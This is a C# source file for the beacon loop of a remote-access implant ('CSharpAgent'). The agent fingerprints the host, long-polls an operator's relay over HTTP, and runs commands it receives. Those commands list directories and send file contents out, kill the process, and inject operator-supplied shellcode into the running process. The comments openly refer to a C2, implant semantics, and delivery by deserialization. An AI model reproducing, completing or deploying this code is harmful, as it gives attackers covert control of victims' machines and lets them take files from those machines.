using System;
using System.Collections.Generic;
using System.IO;
using System.Net;
using System.Text;

namespace CSharpAgent
{
    // The HTTP beacon loop - the SAME wire contract the JScript agent speaks (see the
    // jscript-agent repo's "Beacon contract (v3)", spoken against the HTTP relay's root):
    //
    //   • synchronous POST to H_URL carrying the identity header set (X-Device-Id et al.) on EVERY request
    //     (binary bodies; the JScript agent bridges raw bytes via ADODB.Stream);
    //   • request body = a stream of [u32le length][bytes] frames - every reply owed
    //     since the last POST, empty when none;
    //   • every successful answer is 200 whose body is the same frame stream of the
    //     queued [opcode][payload] commands (batched up to 32 frames / 4 MiB) - an
    //     empty body means nothing is queued, re-POST immediately (the relay's 20–30 s
    //     long-poll hold is the only sleep);
    //   • any non-200 answer or transport failure is FATAL - Run() returns and the
    //     deserialization below us unwinds. No retry loop: presence is re-established by
    //     re-delivery, not by burning CPU against a dead relay.
    internal static class Beacon
    {
        
        internal static void Run(string beaconUrl)
        {
            Logger.Info("[3] Beacon.Run entered - adding Tls12 onto the OS-default TLS mask (|=, never replace)");
            // ADD Tls12 to the OS-default protocol mask - never REPLACE it. The Tls12-only
            // assignment bricked stock Win7: its schannel predates TLS 1.2 (unless KB 3140245
            // is installed), so the HTTPS beacon died before the first POST and the 0x0B
            // handover reported a FALSE success. With |= Win10/11 still negotiate 1.2 while
            // Win7 keeps its legacy protocols - the relay edge accepts TLS 1.0 (the JScript
            // agent's own beacons ride it). The int-cast form works on CLR 2.0 where
            // SecurityProtocolType.Tls12 doesn't exist; stacks that reject the value
            // throw - swallowed.
            try
            {
                ServicePointManager.SecurityProtocol |= (SecurityProtocolType)3072;
            }
            catch { }
#if DEBUG
            // [4] - the mask AS THE RUNTIME SEES IT: 48=Ssl3, 192=Tls1.0, 768=Tls11,
            // 3072=Tls12. Stock Win7 + CLR2 reads 3312 (240|3072) after the |=; a value of
            // exactly 3072 here means the |= landed on a SystemDefault-0 stack and REPLACED
            // the OS defaults - the Tls12-only brick again.
            try
            {
                Logger.Info("[4] tls mask - ServicePointManager.SecurityProtocol = {0}",
                    (int)ServicePointManager.SecurityProtocol);
            }
            catch { }
#endif
            try { ServicePointManager.Expect100Continue = false; }
            catch { }

            var headers = Identity.Build();
            _beaconUrl = beaconUrl;
            _headers = headers;
            var uuid = "";
            for (var i = 0; i < headers.Length; i++)
                if (headers[i][0] == "X-Device-Id") uuid = headers[i][1];
            Log("beaconing to " + beaconUrl + " as " + (uuid != "" ? uuid : "an unidentified machine"));
#if DEBUG
            // [5] - if [3] logged and this never does, Identity.Build threw (WMI/registry
            // access on the box) and the TypeInitializationException killed the process.
            // The OMITTED:… note names the header whose raw value carried wire-unsafe
            // bytes - the ArgumentException that used to kill POST #1 before any I/O.
            Logger.Info("[5] identity - headers built, beaconing as {0}{1}",
                uuid != "" ? uuid : "AN UNIDENTIFIED MACHINE (empty X-Device-Id)",
                Identity.LastCleaningNote != "" ? " | " + Identity.LastCleaningNote : "");
#endif

            // OWED REPLY - the upgrade handover. We were deserialized by a 0x0B Upgrade command
            // that the relay already delivered to the JScript agent on this machine; the
            // requester waiting on the relay's FIFO expects that command's status on the
            // NEXT request body this session sends. That next request is OUR first POST, so it
            // carries status 0 + corrId 0 (chain completed; id 0 = unmatched - the command went
            // to the JScript agent, not us). Harmless when we were NOT started by an upgrade
            // (the relay drops an unsolicited response body with an empty awaiting FIFO).
            var pending = new List<byte[]> { Reply(0, 0) }; // [status:u32][corrId:u32] - the owed reply
            var post = 0;

            try
            {
                while (true)
                {
                    post++;
                    // [6] only on the FIRST POST - healthy idle iterations stay silent (a line
                    // per 20-30 s long-poll would grow the file forever).
                    if (post == 1)
                        Logger.Info("[6] POST #1 - sending {0} bytes, the owed first beacon rides this one", BuildFrames(pending).Length);

                    byte[] responseBody;
    #if DEBUG
                    try { responseBody = Post(beaconUrl, headers, BuildFrames(pending)); }
                    catch (Exception ex)
                    {
                        Logger.Error("[exit] POST #{0} threw - {1} | no inner chain, died before any bytes hit the wire = request SETUP (a header value - see [5]); " +
                            "SecureChannelFailure = the TLS mask/schannel brick", post, Diag.Describe(ex));
                        Log("beacon failed - stopping");
                        return;
                    }
    #else
                    try { responseBody = Post(beaconUrl, headers, BuildFrames(pending)); }
                    catch (Exception) { responseBody = null; }
    #endif
                    if (responseBody == null)
                    {
                        Logger.Error("[exit] POST #{0} not 200 - answer was not a clean 200, fatal per the beacon contract (no retry loop)", post);
                        Logger.Error("[exit] beacon failed - stopping");
                        return;
                    }
                    if (post == 1)
                        Logger.Info("[7] POST #1 ok - got {0} bytes back, transport established" +
                            (responseBody.Length == 0 ? "; empty body = nothing queued, entering the silent beacon loop" : ""), responseBody.Length);


                    pending.Clear();
                    var frames = ParseFrames(responseBody);
                    if (frames == null)
                    {
                        Logger.Error("[exit] malformed - response body is not a valid [u32le len][bytes] frame stream, fatal");
                        return; // malformed body - fatal, same as a bad status
                    }
                    if (frames.Count == 0) continue;
                    foreach (var command in frames)
                    {
    #if DEBUG
                        Logger.Info("[cmd] 0x{0:X2} - command frame, {1} bytes, corrId {2}",
                            command.Length > 0 ? command[0] : (byte)0, command.Length,
                            command.Length >= 5 ? BitConverter.ToUInt32(command, 1) : 0);
    #endif
                        var reply = Dispatch(command);
                        if (reply != null) pending.Add(reply); // Exit never returns from Dispatch
                    }
                }
            }
            finally
            {
                // Every listing the loop opened dies with it: a directory handle left behind
                // would keep a removable volume from ejecting.
                ListingCursors.Default.CloseAll();
            }
        }

        // --- Log fast path (X-Log-Only: 1) ---------------------------------------
        //
        // Same fire-and-forget contract the JScript agent speaks: POST with the full
        // identity header set plus X-Log-Only: 1, body = one frame holding the UTF-8
        // line. The relay answers an EMPTY 200 IMMEDIATELY (no long-poll hold) and
        // broadcasts an agent_log event to the operator's events feed. NEVER fatal - a
        // failed ship is swallowed - and there is no local echo at all (headless host).

        private static string _beaconUrl;
        private static string[][] _headers;

        internal static void Log(string line)
        {
            if (_beaconUrl == null || _headers == null) return; // not beaconing yet - nothing to ship on
            try
            {
                var bytes = Encoding.UTF8.GetBytes(line);
                var body = new byte[4 + bytes.Length];
                BitConverter.GetBytes(bytes.Length).CopyTo(body, 0);
                bytes.CopyTo(body, 4);

                var request = (HttpWebRequest)WebRequest.Create(_beaconUrl);
                request.Method = "POST";
                request.ContentType = "application/octet-stream";
                // The relay answers immediately (no long-poll) - a short ceiling keeps a
                // wedged relay from stalling the beacon loop for a full minute per line.
                request.Timeout = 15000;
                request.ReadWriteTimeout = 15000;
                for (var i = 0; i < _headers.Length; i++)
                    request.Headers.Add(_headers[i][0], _headers[i][1]);
                request.Headers.Add("X-Log-Only", "1");
                request.ContentLength = body.Length;
                using (var stream = request.GetRequestStream())
                    stream.Write(body, 0, body.Length);
                try { request.GetResponse().Close(); }
                catch (WebException) { } // 4xx/5xx from the log path is irrelevant
            }
            catch { }
        }

        // Command dispatch. Commands arrive as [opcode][corrId:u32le][payload...] - the id is
        // echoed in every reply after the status: [status:u32][corrId:u32] (id 0 = unmatched).
        // Exit (0x0A) never returns - it kills the host process (and any
        // agent injected into it: correct "terminate implant" semantics). The file commands
        // (0x05-0x07) and UpgradeNative (0x0C) are its categories; everything else - the
        // deserialization UpgradeNetFramework included - replies status 2 (unknown for this
        // breed), mirroring how the JScript agent treats every command but its own.
        private static byte[] Dispatch(byte[] command)
        {
            var corrId = command.Length >= 5 ? BitConverter.ToUInt32(command, 1) : 0;
            if (command.Length == 0) return Reply(2, 0);
            if (command[0] == 10)
            {
                Logger.Error("[exit] cmd 0x0A - operator Exit, Environment.Exit(0) kills this process now");
                Environment.Exit(0);
                return null; // unreachable - Exit never returns
            }
            if (command[0] == 12)
            {
                // Payload after the corrId: [binLen:u32le][PIC binary][ASCII `NAME=value` env
                // lines] (the same env-line style the 0x0B headers use). The PIC bytes RIDE THE
                // COMMAND - the C2 fetched them browser-side and embedded them, so there is no
                // runtime download and no A_URL anywhere; W_URL (the relay the injected
                // WebSocket agent reads from the process env) is the only current env var. We
                // stay resident afterwards: the injected agent runs in THIS process, so
                // exiting would kill it too.
                try
                {
                    var binLen = command.Length >= 9 ? BitConverter.ToInt32(command, 5) : 0;
                    if (binLen <= 0 || binLen > command.Length - 9)
                    {
                        Logger.Error("[exit] 0x0C - bad or missing payload length, replying status 1 (nothing to inject)");
                        return Reply(1, corrId); // no/short payload ⇒ nothing to inject
                    }
                    var payload = new byte[binLen];
                    Array.Copy(command, 9, payload, 0, binLen);
                    var start = 9 + binLen;
                    while (start < command.Length)
                    {
                        var nl = Array.IndexOf(command, (byte)'\n', start);
                        var end = nl < 0 ? command.Length : nl;
                        var line = Encoding.ASCII.GetString(command, start, end - start).TrimEnd('\r');
                        var eq = line.IndexOf('=');
                        if (eq > 0)
                            Environment.SetEnvironmentVariable(line.Substring(0, eq), line.Substring(eq + 1),
                                EnvironmentVariableTarget.Process);
                        if (nl < 0) break;
                        start = nl + 1;
                    }

                    Logger.Info("[0x0C] inject - payload {0} bytes taken from the command, calling ShellcodeRunner.RunPayload", payload.Length);
                    ShellcodeRunner.RunPayload(payload);

                    Logger.Info("[0x0C] done - PIC agent injected into this process, staying resident, replying status 0");
                    return Reply(0, corrId);
                }
#if DEBUG
                catch (Exception ex)
                {
                    Logger.Error("[exit] 0x0C failed {0}", Diag.Describe(ex));
                    return Reply(1, corrId);
                }
#else
                catch (Exception)
                {
                    return Reply(1, corrId);
                }
#endif
            }
            if(command[0] == 5 || command[0]==6 || command[0] == 7)
            {
                try
                {
                    byte[] body;
                    if(command[0] == 5)
                    {
                        // ListDirectory answers for itself, in the C2's own shapes: a whole
                        // directory or one page of a larger one, a refusal with its cause
                        // ([status 1][cause u32]), or the bare status word that acknowledges a
                        // CLOSE - so it carries the reply's status.
                        byte[] listingBody;
                        return ReplyWithBody(FileSystemCommands.ListDirectory(command, out listingBody), corrId, listingBody);
                    }
                    else
                    {
                        if (command.Length < 5 + 16 + 2)
                            return Reply(1, corrId);
                        var path = FileSystemCommands.DecodePath(command, 5 + 16);
                        if (path == null)
                            body = null;
                        else if (command[0] == 6)
                            body = FileSystemCommands.GetFileContent(path,
                                BitConverter.ToUInt64(command, 5 + 8),  
                                BitConverter.ToUInt64(command, 5));
                        else
                            body = FileSystemCommands.GetFileChunkHash(path,
                                BitConverter.ToUInt64(command, 5 + 8),
                                BitConverter.ToUInt64(command, 5));  
                    }
                    if (body == null)
                        Logger.Error("[fs] 0x0{0} filesystem operation failed - replying status 1 (path/open/read/encode failure; see Fs.cs)", command[0]);
                    return body == null ? Reply(1, corrId) : ReplyWithBody(0, corrId, body);
                }

#if DEBUG
                catch (Exception ex)
                {
                    Logger.Error("[exit] fs 0x0{0} threw {1}", command[0], Diag.Describe(ex));
                    return Reply(1, corrId);
                }
#else
                catch (Exception)
                {
                    return Reply(1, corrId);
                }
#endif
            }
            return Reply(2, corrId);
        }

        /// <summary>Build a reply frame: [status:u32le][corrId:u32le].</summary>
        private static byte[] Reply(uint status, uint corrId)
        {
            var frame = new byte[8];
            BitConverter.GetBytes(status).CopyTo(frame, 0);
            BitConverter.GetBytes(corrId).CopyTo(frame, 4);
            return frame;
        }

        private static byte[] ReplyWithBody(uint status, uint corrId, byte[] body)
        {
            var frame = new byte[8 + body.Length];
            BitConverter.GetBytes(status).CopyTo(frame, 0);
            BitConverter.GetBytes(corrId).CopyTo(frame, 4);
            for (var i = 0; i < body.Length; i++)
                frame[8 + i] = body[i];
            return frame;
        }

        // One beacon round trip: POST the v3-bin frame stream, return the raw response
        // body bytes, or null when the answer is anything but a clean 200. Transport-level
        // failures throw to the caller.
        private static byte[] Post(string url, string[][] headers, byte[] body)
        {
            var request = (HttpWebRequest)WebRequest.Create(url);
            request.Method = "POST";
            request.ContentType = "application/octet-stream";
            // The relay holds each request 20–30 s server-side; keep generous headroom over
            // that window (the JScript agent's receive timeout is 45 s for the same reason).
            request.Timeout = 60000;
            request.ReadWriteTimeout = 60000;
            for (var i = 0; i < headers.Length; i++)
                request.Headers.Add(headers[i][0], headers[i][1]);

            request.ContentLength = body.Length;
            using (var stream = request.GetRequestStream())
                stream.Write(body, 0, body.Length);

            using (var response = (HttpWebResponse)request.GetResponse())
            {
                if (response.StatusCode != HttpStatusCode.OK) return null;
                using (var ms = new MemoryStream())
                {
                    CopyStream(response.GetResponseStream(), ms);
                    return ms.ToArray();
                }
            }
        }

        // --- Binary framing ([u32le length][bytes] per frame - see the contract header) ---

        private static byte[] BuildFrames(List<byte[]> frames)
        {
            var total = 0;
            for (var i = 0; i < frames.Count; i++) total += 4 + frames[i].Length;
            var body = new byte[total];
            var offset = 0;
            for (var i = 0; i < frames.Count; i++)
            {
                var frame = frames[i];
                BitConverter.GetBytes(frame.Length).CopyTo(body, offset);
                frame.CopyTo(body, offset + 4);
                offset += 4 + frame.Length;
            }
            return body;
        }

        /// <summary>Parse a v3-bin body into its frames. Null = malformed (caller treats it
        /// as fatal, same as a non-200). An empty body parses to zero frames.</summary>
        private static List<byte[]> ParseFrames(byte[] body)
        {
            var frames = new List<byte[]>();
            var offset = 0;
            while (offset < body.Length)
            {
                if (offset + 4 > body.Length) return null;
                var length = BitConverter.ToInt32(body, offset);
                offset += 4;
    
                if (length < 0 || length > body.Length - offset) return null;
                var frame = new byte[length];
                Buffer.BlockCopy(body, offset, frame, 0, length);
                frames.Add(frame);
                offset += length;
            }
            return frames;
        }

        private static void CopyStream(Stream source, MemoryStream target)
        {
            var buffer = new byte[64 * 1024];
            int read;
            while ((read = source.Read(buffer, 0, buffer.Length)) > 0)
                target.Write(buffer, 0, read);
        }
    }
}
